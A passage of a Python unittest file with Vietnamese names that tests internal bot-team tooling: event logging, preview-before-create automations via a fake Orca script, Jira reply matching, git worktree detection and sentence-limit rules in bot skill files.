        self.assertEqual(lenh("jarvis", "ok chốt nhé")[0], 0)
        lenh("jarvis", "Chốt bản hai")
        self.assertEqual(len((self.bh / "su-kien.jsonl").read_text(encoding="utf-8").splitlines()), 2)

    @unittest.skipIf(sys.platform.startswith("win"), "Orca giả là script có shebang")
    def test_tao_automation_chi_cai_thieu(self):
        kho = self.tam / "auto.json"
        kho.write_text(json.dumps([{"name": "Kiểm treo mỗi giờ", "enabled": False}]), encoding="utf-8")
        self.orca_gia(f"p = {str(kho)!r}\nd = json.load(open(p))\n"
                      "if a[1] == 'create':\n    d.append({'name': a[a.index('--name') + 1], 'enabled': True}); json.dump(d, open(p, 'w'))\n"
                      "print(json.dumps({'automations': d}))")
        lenh = ["--ho-so", str(self.f_hs), "--tao-automation"]
        im_lang(orca_bot.main, lenh)
        self.assertFalse([g for g in self.da_goi() if g[1] == "create"])                       # xem trước không tạo
        ma, ra = im_lang(orca_bot.main, [*lenh, "--that"])
        self.assertEqual(ma, 0, ra)
        self.assertIn("đang TẮT", ra)
        self.assertEqual([g[g.index("--name") + 1] for g in self.da_goi() if g[1] == "create"], ["Karen sổ tuần đội bot"])

    def test_so_comment_jira(self):
        the, doc = self.tam / "the", self.tam / "doc"
        the.mkdir(), doc.mkdir()
        for ten, tt in (("a.md", "da-dang"), ("b.md", "da-dang"), ("c.md", "nhap")):
            (the / ten).write_text(f"---\ntrang_thai: {tt}\n---\n## Nháp trả lời\n\n```\n[Trả lời QC] Khoá *15 phút*.\n```\n## Khác\n",
                                   encoding="utf-8")
        (doc / "a.md").write_text("[Trả lời QC]  Khoá 15 phút.\n", encoding="utf-8")
        (doc / "b.md").write_text("[Trả lời QC] Khoá 5 phút.\n", encoding="utf-8")
        ma, ra = im_lang(so_jira.main, ["--the", str(the), "--jira", str(doc)])
        self.assertEqual(ma, 1)
        self.assertIn("a: KHỚP", ra)
        self.assertIn("b: LỆCH", ra)
        self.assertNotIn("c:", ra)

    def test_worktree_prism(self):
        kho = self.tam / "prism"
        kho.mkdir()
        git(kho, "init", "-q")
        git(kho, "-c", "user.name=t", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", "commit", "-q",
            "--allow-empty", "-m", "a")
        self.assertEqual(cai_dat.worktree_khac(kho), [])
        git(kho, "worktree", "add", "-q", str(self.tam / "wt"))
        self.assertEqual([p.name for p in cai_dat.worktree_khac(kho)], ["wt"])

    # ---- 8, 9: luật
    def test_luat_8_cau_va_uy_quyen(self):
        doc_ = lambda r: (GOC / r).read_text(encoding="utf-8")
        self.assertIn("tối đa 8 câu", doc_("guidelines/luat-chung.md"))
        for r in ("bots/vision/skills/vision-xu-ly-cau-hoi/SKILL.md", "bots/jarvis/skills/jarvis-dieu-phoi/SKILL.md"):
            self.assertRegex(doc_(r), r"[Tt]ối đa 8 câu")
            self.assertNotRegex(doc_(r), r"[Tt]ối đa 4 câu")
        self.assertIn("## Uỷ quyền cho việc này", doc_("bots/jarvis/skills/jarvis-nhan-viec/SKILL.md"))
